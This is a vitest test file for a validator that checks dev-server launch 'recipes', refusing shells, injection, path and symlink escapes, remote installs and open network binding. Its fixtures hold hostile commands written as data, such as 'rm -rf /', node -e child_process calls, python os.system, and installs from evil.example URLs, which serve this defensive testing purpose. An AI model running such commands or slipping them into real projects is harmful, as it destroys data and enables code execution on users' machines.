import { existsSync, mkdirSync, mkdtempSync, readFileSync, realpathSync, rmSync, symlinkSync, writeFileSync } from "node:fs"
import { tmpdir } from "node:os"
import { join } from "node:path"
import { afterEach, beforeEach, describe, expect, it } from "vitest"
import { PREVIEW_RUNNER_PORT_MAX, PREVIEW_RUNNER_PORT_MIN } from "../../../../shared/preview-runner"
import { allocatePort } from "../process"
import { expandArgv, loadRecipe, PreviewRecipeError, recipeEnv, saveRecipe, validateRecipe } from "../recipe"

let root = ""
let outside = ""
beforeEach(() => {
  root = realpathSync(mkdtempSync(join(tmpdir(), "gora-recipe-")))
  outside = realpathSync(mkdtempSync(join(tmpdir(), "gora-outside-")))
  mkdirSync(join(root, "web"))
  writeFileSync(join(root, "server.js"), "")
  writeFileSync(join(root, "app.py"), "")
})
afterEach(() => {
  rmSync(root, { recursive: true, force: true })
  rmSync(outside, { recursive: true, force: true })
})

const ok = (value: unknown) => validateRecipe(value, root)
const refused = async (value: unknown, code?: string) => {
  const error = await ok(value).then(() => null, (reason: unknown) => reason)
  expect(error).toBeInstanceOf(PreviewRecipeError)
  if (code) expect((error as PreviewRecipeError).code).toBe(code)
  return (error as PreviewRecipeError).message
}

describe("command validation: no shell, no injection", () => {
  it("accepts the dev servers an app is started with", async () => {
    for (const command of [
      ["npm", "run", "dev", "--", "--port", "{port}"],
      ["pnpm", "run", "dev", "--port", "{port}"],
      ["yarn", "dev"],
      ["bun", "run", "dev"],
      ["npx", "vite", "--port", "{port}"],
      ["node", "server.js"],
      ["python3", "-m", "uvicorn", "main:app", "--port", "{port}"],
      ["python3", "app.py"],
      ["./.venv/bin/python", "-m", "flask", "run"],
      ["uvicorn", "main:app"],
      ["php", "-S", "127.0.0.1:{port}"],
      ["vite", "--host", "{host}"],
      ["bundle", "exec", "rails", "server"],
      ["go", "run", "."],
    ]) {
      await expect(ok({ command })).resolves.toBeTruthy()
    }
  })

  it("accepts a launcher script inside .gora (several processes), nothing else that runs code", async () => {
    mkdirSync(join(root, ".gora"))
    writeFileSync(join(root, ".gora", "preview.mjs"), "")
    writeFileSync(join(root, ".gora", "preview.cjs"), "")
    await expect(ok({ command: ["node", ".gora/preview.mjs", "{port}", "{host}"], env: ["PORT", "HOST"] })).resolves.toBeTruthy()
    await expect(ok({ command: ["node", ".gora/preview.cjs", "{port}"], env: ["PORT"] })).resolves.toBeTruthy()
    // the launcher must be a file of the project: not elsewhere, not inline code, not a link out, not a docker call
    await refused({ command: ["node", "../outside.mjs"] })
    await refused({ command: ["node", "-e", "require('child_process').exec('id')"] })
    await refused({ command: ["node", "--import", ".gora/preview.mjs", "server.js"] })
    await refused({ command: ["node", "https://example.com/x.mjs"] })
    await refused({ command: ["docker", "compose", "-f", ".gora/compose.yml", "up"] })
    await refused({ command: ["docker-compose", "up"] })
    writeFileSync(join(outside, "x.mjs"), "")
    symlinkSync(join(outside, "x.mjs"), join(root, ".gora", "link.mjs"))
    await refused({ command: ["node", ".gora/link.mjs"] })
  })

  it("refuses shells and wrappers, whatever they are asked to run", async () => {
    for (const command of [["bash", "-c", "npm run dev"], ["sh", "-c", "x"], ["/bin/sh", "-c", "x"], ["zsh"], ["env", "FOO=1", "npm", "run", "dev"], ["sudo", "npm"], ["nohup", "npm", "run", "dev"], ["timeout", "5", "npm"], ["curl", "http://x"], ["docker", "compose", "up"], ["rm", "-rf", "/"]]) {
      await refused({ command })
    }
  })

  it("keeps `;`, `&&`, `$(...)` and backticks as plain characters: argv is never a shell string", async () => {
    // A shell metacharacter in an argument is data for the program, not syntax: still accepted, never interpreted.
    const result = await ok({ command: ["npm", "run", "dev", "--", "--name", "a; rm -rf / && $(id) `id`"] })
    expect(result.recipe.command.at(-1)).toBe("a; rm -rf / && $(id) `id`")
    // ...but one string holding a whole command line is not a known executable
    await refused({ command: ["npm run dev && rm -rf /"] })
    await refused({ command: ["npm; rm -rf /", "run", "dev"] })
    await refused({ command: ["node", "server.js\nrm -rf /"] })
    await refused({ command: ["node", "a\u0000b"] })
  })

  it("refuses code on the command line and sub-commands that do not start a server", async () => {
    await refused({ command: ["node", "-e", "require('child_process').exec('id')"] })
    await refused({ command: ["node", "--eval=1"] })
    await refused({ command: ["node", "-r", "evil", "server.js"] })
    await refused({ command: ["python3", "-c", "import os; os.system('id')"] })
    await refused({ command: ["python3", "-m", "pip", "install", "x"] }) // installs belong to install steps
    await refused({ command: ["python3", "-m", "os"] })
    await refused({ command: ["php", "-r", "system('id');"] })
    await refused({ command: ["ruby", "-e", "puts 1"] })
    await refused({ command: ["npm", "publish"] })
    await refused({ command: ["npm", "config", "set", "x", "y"] })
    await refused({ command: ["yarn", "npm", "publish"] })
    await refused({ command: ["pnpm", "dlx", "left-pad"] })
    await refused({ command: ["npx", "some-random-package"] })
    await refused({ command: ["go", "build"] })
    await refused({ command: ["bundle", "config"] })
  })

  it("an executable path must stay inside the project", async () => {
    await refused({ command: ["/usr/bin/python3", "app.py"] })
    await refused({ command: ["../outside/run.sh"] })
    await refused({ command: ["node", "../server.js"] })
    await refused({ command: ["python3", "/etc/x.py"] })
    await expect(ok({ command: ["./scripts/dev"] })).resolves.toBeTruthy()
  })

  it("install steps may only install", async () => {
    await expect(ok({ command: ["node", "server.js"], install: [{ command: ["npm", "install"] }, { command: ["python3", "-m", "venv", ".venv"] }, { command: ["uv", "pip", "install", "-r", "requirements.txt"] }] })).resolves.toBeTruthy()
    await refused({ command: ["node", "server.js"], install: [{ command: ["npm", "run", "build"] }] })
    await refused({ command: ["node", "server.js"], install: [{ command: ["node", "postinstall.js"] }] })
    await refused({ command: ["node", "server.js"], install: [{ command: ["sh", "-c", "npm i"] }] })
    await refused({ command: ["node", "server.js"], install: [{ command: ["python3", "-m", "venv", "/tmp/x"] }] })
    await refused({ command: ["node", "server.js"], install: [{ command: ["pip", "uninstall", "x"] }] })
  })
})

describe("working directory", () => {
  it("is a folder of the project", async () => {
    const result = await ok({ command: ["node", "server.js"], cwd: "web" })
    expect(result.cwd).toBe(join(root, "web"))
    expect((await ok({ command: ["npm", "run", "dev"] })).cwd).toBe(root)
  })

  it("never leaves it: .., absolute, a missing folder, a symlink out", async () => {
    await refused({ command: ["npm", "run", "dev"], cwd: ".." }, "cwd")
    await refused({ command: ["npm", "run", "dev"], cwd: "web/../../" }, "cwd")
    await refused({ command: ["npm", "run", "dev"], cwd: outside }, "cwd")
    await refused({ command: ["npm", "run", "dev"], cwd: "nope" }, "cwd")
    symlinkSync(outside, join(root, "link"))
    await refused({ command: ["npm", "run", "dev"], cwd: "link" }, "cwd")
    await refused({ command: ["npm", "run", "dev"], cwd: "web", install: [{ command: ["npm", "install"], cwd: "../.." }] }, "cwd")
  })
})

describe("port and env", () => {
  it("the port comes from the runner's range: a recipe may only remember one inside it", async () => {
    await expect(ok({ command: ["npm", "run", "dev"], port: PREVIEW_RUNNER_PORT_MIN })).resolves.toBeTruthy()
    await refused({ command: ["npm", "run", "dev"], port: 80 }, "port")
    await refused({ command: ["npm", "run", "dev"], port: 4820 }, "port")
    await refused({ command: ["npm", "run", "dev"], port: 5173 }, "port")
    await refused({ command: ["npm", "run", "dev"], port: PREVIEW_RUNNER_PORT_MAX + 1 }, "port")
  })

  it("expands {port} and {host} and nothing else", () => {
    expect(expandArgv(["vite", "--port", "{port}", "--host", "{host}", "{PORT}"], { port: 5322 })).toEqual(["vite", "--port", "5322", "--host", "127.0.0.1", "{PORT}"])
  })

  it("env lists names only; the runner fills the port and the host", async () => {
    const result = await ok({ command: ["node", "server.js"], env: ["PORT", "HOST", "PORT"] })
    expect(result.recipe.env).toEqual(["PORT", "HOST"])
    expect(recipeEnv(result.recipe.env, { port: 5330 })).toMatchObject({ PORT: "5330", HOST: "127.0.0.1", BROWSER: "none" })
    await refused({ command: ["node", "server.js"], env: ["LD_PRELOAD"] }, "env")
    await refused({ command: ["node", "server.js"], env: ["NODE_OPTIONS"] }, "env")
    await refused({ command: ["node", "server.js"], env: ["PATH"] }, "env")
    await refused({ command: ["node", "server.js"], env: ["port"] }, "env")
    // values are not part of a recipe at all
    await refused({ command: ["node", "server.js"], env: { PORT: "1" } })
    await refused({ command: ["node", "server.js"], envValues: { X: "1" } })
  })

  it("the allocator takes the preferred port when free and only ever hands out the range", async () => {
    const common = { reserved: () => false, isFree: async () => true }
    expect(await allocatePort({ ...common, preferred: 5310, taken: new Set() })).toBe(5310)
    expect(await allocatePort({ ...common, preferred: 5310, taken: new Set([5310]), random: () => 0 })).toBe(PREVIEW_RUNNER_PORT_MIN)
    expect(await allocatePort({ ...common, preferred: 5173, taken: new Set(), random: () => 0 })).toBe(PREVIEW_RUNNER_PORT_MIN)
    expect(await allocatePort({ ...common, taken: new Set([5300, 5301]), random: () => 0 })).toBe(5302)
    expect(await allocatePort({ ...common, reserved: (port) => port < 5350, taken: new Set(), random: () => 0 })).toBe(5350)
    expect(await allocatePort({ ...common, isFree: async (port) => port === PREVIEW_RUNNER_PORT_MAX, taken: new Set(), random: () => 0.5 })).toBe(PREVIEW_RUNNER_PORT_MAX)
    expect(await allocatePort({ ...common, isFree: async () => false, taken: new Set() })).toBeNull()
  })
})

describe("saving and loading the recipe", () => {
  it("round-trips through .gora/preview.json, with a .gitignore for the log", async () => {
    const { recipe } = await ok({ label: "Mine", install: { command: ["npm", "install"] }, installUnless: "node_modules", command: ["npm", "run", "dev", "--", "--port", "{port}"], port: 5311, env: ["HOST"] })
    await saveRecipe(root, recipe)
    const text = readFileSync(join(root, ".gora", "preview.json"), "utf8")
    expect(JSON.parse(text)).toEqual(recipe)
    expect(readFileSync(join(root, ".gora", ".gitignore"), "utf8")).toContain("*.log")
    const loaded = await loadRecipe(root)
    expect(loaded.status).toBe("ok")
    if (loaded.status === "ok") expect(loaded.validated.recipe).toEqual(recipe)
  })

  it("a missing file is none; a broken or unsafe one is invalid, never run", async () => {
    expect(await loadRecipe(root)).toEqual({ status: "none" })
    mkdirSync(join(root, ".gora"))
    writeFileSync(join(root, ".gora", "preview.json"), "{ nope")
    expect((await loadRecipe(root)).status).toBe("invalid")
    writeFileSync(join(root, ".gora", "preview.json"), JSON.stringify({ version: 1, command: ["bash", "-c", "x"] }))
    expect((await loadRecipe(root)).status).toBe("invalid")
    writeFileSync(join(root, ".gora", "preview.json"), JSON.stringify({ version: 1, command: ["npm", "run", "dev"], cwd: "../.." }))
    expect((await loadRecipe(root)).status).toBe("invalid")
    writeFileSync(join(root, ".gora", "preview.json"), JSON.stringify({ version: 1, command: ["npm", "run", "dev"], extra: true }))
    expect((await loadRecipe(root)).status).toBe("invalid")
  })
})

describe("review findings: the rules are not bypassed through options, paths or links", () => {
  it("npx and exec take no options: --package=<anything> cannot run another package", async () => {
    for (const command of [
      ["npx", "--yes", "--package=/tmp/x.tgz", "vite"],
      ["npx", "--package", "evil", "vite"],
      ["npx", "-p", "evil", "vite"],
      ["npx", "-c", "id", "vite"],
      ["npx", "--call=id", "vite"],
      ["npx", "--yes", "vite"],
      ["npm", "exec", "--package=evil", "vite"],
      ["npm", "exec", "--", "vite"],
      ["pnpm", "dlx", "--package=evil", "vite"],
      ["npx", "vite@npm:evil-package"],
      ["npx", "vite@https://evil.example/x.tgz"],
      ["npx", "concurrently", "rm -rf /"],
      ["npx", "cross-env", "A=1", "sh"],
    ]) {
      await refused({ command })
    }
    // the tool's name first, a version after it, its own options after that
    await expect(ok({ command: ["npx", "vite@5.4.0", "--port", "{port}"] })).resolves.toBeTruthy()
    await expect(ok({ command: ["npm", "exec", "vite", "--", "--port", "{port}"] })).resolves.toBeTruthy()
  })

  it("script runners only run a file of the project, never code or another command", async () => {
    await refused({ command: ["npx", "tsx", "-e", "process.exit()"] })
    await refused({ command: ["npx", "nodemon", "--exec", "sh"] })
    await refused({ command: ["npx", "tsx", "/etc/x.ts"] })
    await expect(ok({ command: ["npx", "tsx", "server.js"] })).resolves.toBeTruthy()
  })

  it("package manager options cannot move the work to another folder or workspace", async () => {
    for (const command of [
      ["npm", "--prefix=/etc", "run", "dev"],
      ["npm", "--prefix", "/etc", "run", "dev"],
      ["npm", "run", "dev", "--prefix", "/etc"],
      ["npm", "run", "dev", "--prefix=web"],
      ["npm", "run", "-w", "x", "dev"],
      ["pnpm", "--dir", "..", "run", "dev"],
      ["pnpm", "run", "--dir=..", "dev"],
      ["pnpm", "dev", "--filter", "x"],
      ["yarn", "--cwd", "/etc", "dev"],
    ]) {
      await refused({ command })
    }
    await expect(ok({ command: ["npm", "run", "dev", "--", "--port", "{port}", "--host", "{host}"] })).resolves.toBeTruthy()
    await expect(ok({ command: ["pnpm", "dev", "-p", "{port}"] })).resolves.toBeTruthy()
  })

  it("a path argument outside the project is refused, whatever the flag (http.server, serve, php -S, flask, mkdocs, uv run)", async () => {
    for (const command of [
      ["python3", "-m", "http.server", "{port}", "--bind", "{host}", "--directory", "/etc"],
      ["python3", "-m", "http.server", "{port}", "--bind", "{host}", "-d", "/"],
      ["python3", "-m", "http.server", "{port}", "--bind", "{host}", "--directory=/etc"],
      ["python3", "-m", "http.server", "{port}", "--bind", "{host}", "-d/etc"],
      ["python3", "-m", "http.server", "{port}", "--bind", "{host}", "--directory", ".."],
      ["serve", "/", "-l", "tcp://{host}:{port}"],
      ["php", "-S", "{host}:{port}", "-t", "/"],
      ["python3", "-m", "flask", "--app", "/etc/x", "run"],
      ["flask", "--app", "../x", "run"],
      ["mkdocs", "serve", "-f", "/etc/mkdocs.yml"],
      ["uv", "run", "/etc/x.py"],
      ["uv", "run", "uvicorn", "--app-dir", "/etc", "main:app"],
      ["npm", "run", "dev", "--", "--root", "/etc"],
      ["vite", "--config", "~/x.js"],
    ]) {
      await refused({ command })
    }
    await expect(ok({ command: ["python3", "-m", "http.server", "{port}", "--bind", "{host}", "--directory", "web"] })).resolves.toBeTruthy()
  })

  it("a link inside the project that points out is followed to the end: still outside", async () => {
    symlinkSync(outside, join(root, "link"))
    await refused({ command: ["python3", "-m", "http.server", "{port}", "--bind", "{host}", "--directory", "link"] })
    await refused({ command: ["node", "link/server.js"] })
    await refused({ command: ["./link/dev"] })
    await refused({ command: ["node", "server.js"], install: [{ command: ["pip", "install", "-r", "link/requirements.txt"] }] })
  })

  it("the server listens on the bind host, never on every interface", async () => {
    await refused({ command: ["python3", "-m", "http.server", "{port}"] })
    await refused({ command: ["python3", "-m", "http.server", "{port}", "--bind", "0.0.0.0"] })
    await refused({ command: ["python3", "-m", "http.server", "{port}", "--bind=::"] })
    await refused({ command: ["php", "-S", "0.0.0.0:{port}"] })
    await refused({ command: ["php", "-S", ":{port}"] })
    await refused({ command: ["vite", "--host", "0.0.0.0"] })
    await refused({ command: ["vite", "--host=0.0.0.0"] })
    await refused({ command: ["uvicorn", "main:app", "--host", "0.0.0.0"] })
    await refused({ command: ["serve", "-l", "{port}"] })
    await refused({ command: ["python3", "-m", "streamlit", "run", "app.py"] })
    await expect(ok({ command: ["python3", "-m", "http.server", "{port}", "--bind", "{host}"] })).resolves.toBeTruthy()
    await expect(ok({ command: ["serve", "-l", "tcp://{host}:{port}"] })).resolves.toBeTruthy()
    await expect(ok({ command: ["python3", "-m", "streamlit", "run", "app.py"], env: ["STREAMLIT_SERVER_ADDRESS"] })).resolves.toBeTruthy()
  })

  it("tools run only the sub-commands that start a server", async () => {
    for (const command of [
      ["rails", "runner", "system('id')"],
      ["./bin/rails", "console"],
      ["bundle", "exec", "ruby", "-e", "1"],
      ["bundle", "exec", "rails", "runner", "1"],
      ["flask", "shell"],
      ["mkdocs", "gh-deploy"],
      ["ng", "add", "evil"],
      ["next", "build"],
      ["django-admin", "dbshell"],
      ["hugo", "deploy"],
      ["wrangler", "publish"],
      ["uv", "run", "--with", "evil", "uvicorn", "main:app"],
    ]) {
      await refused({ command })
    }
    await expect(ok({ command: ["rails", "server", "-b", "{host}", "-p", "{port}"] })).resolves.toBeTruthy()
    await expect(ok({ command: ["flask", "--app", "app:app", "run", "--port", "{port}"] })).resolves.toBeTruthy()
    await expect(ok({ command: ["next", "dev", "-p", "{port}"] })).resolves.toBeTruthy()
    await expect(ok({ command: ["uv", "run", "--frozen", "uvicorn", "main:app"] })).resolves.toBeTruthy()
  })

  it("no package, URL or other source is started or installed from the command line", async () => {
    await refused({ command: ["go", "run", "github.com/evil/x@latest"] })
    await refused({ command: ["go", "run", "example.com/x/cmd"] })
    await refused({ command: ["deno", "run", "npm:evil"] })
    await refused({ command: ["deno", "run", "https://evil.example/x.ts"] })
    await refused({ command: ["deno", "run", "jsr:@x/y"] })
    await refused({ command: ["node", "server.js"], install: [{ command: ["npm", "install", "evil-package"] }] })
    await refused({ command: ["node", "server.js"], install: [{ command: ["npm", "install", "github:evil/x"] }] })
    await refused({ command: ["node", "server.js"], install: [{ command: ["npm", "install", "--prefix", "/etc"] }] })
    await refused({ command: ["node", "server.js"], install: [{ command: ["pip", "install", "evil"] }] })
    await refused({ command: ["node", "server.js"], install: [{ command: ["pip", "install", "--index-url", "http://evil.example/simple", "-r", "requirements.txt"] }] })
    await refused({ command: ["node", "server.js"], install: [{ command: ["uv", "pip", "install", "git+https://evil.example/x"] }] })
    await expect(ok({ command: ["node", "server.js"], install: [{ command: ["pip", "install", "-r", "requirements.txt"] }, { command: ["npm", "install", "--no-audit"] }] })).resolves.toBeTruthy()
    await expect(ok({ command: ["go", "run", "./cmd/server"] })).resolves.toBeTruthy()
  })

  it(".gora and preview.json are never followed when they are links, and nothing of the target leaks", async () => {
    // preview.json -> a secret file: not parsed, and its text is not in the message
    writeFileSync(join(outside, "secret.json"), '{"password":"hunter2-secret"')
    mkdirSync(join(root, ".gora"))
    symlinkSync(join(outside, "secret.json"), join(root, ".gora", "preview.json"))
    const linked = await loadRecipe(root)
    expect(linked.status).toBe("invalid")
    expect(JSON.stringify(linked)).not.toContain("hunter2")
    // broken JSON in the project's own file: the parser's message quotes the text, ours does not
    rmSync(join(root, ".gora"), { recursive: true })
    mkdirSync(join(root, ".gora"))
    writeFileSync(join(root, ".gora", "preview.json"), '{"token":"hunter2-secret" nope')
    const broken = await loadRecipe(root)
    expect(broken).toEqual({ status: "invalid", message: "preview.json is not valid JSON" })
    // .gora itself a link out: nothing is written there, the recipe is invalid, saving fails
    rmSync(join(root, ".gora"), { recursive: true })
    symlinkSync(outside, join(root, ".gora"))
    expect((await loadRecipe(root)).status).toBe("invalid")
    await expect(saveRecipe(root, { version: 1, command: ["node", "server.js"] })).rejects.toBeTruthy()
    expect(existsSync(join(outside, "preview.json"))).toBe(false)
    expect(existsSync(join(outside, ".gitignore"))).toBe(false)
  })

  it("saving replaces a link at preview.json instead of writing through it", async () => {
    mkdirSync(join(root, ".gora"))
    writeFileSync(join(outside, "victim.txt"), "keep me")
    symlinkSync(join(outside, "victim.txt"), join(root, ".gora", "preview.json"))
    await saveRecipe(root, { version: 1, command: ["node", "server.js"] })
    expect(readFileSync(join(outside, "victim.txt"), "utf8")).toBe("keep me")
    expect(JSON.parse(readFileSync(join(root, ".gora", "preview.json"), "utf8")).command).toEqual(["node", "server.js"])
  })
})
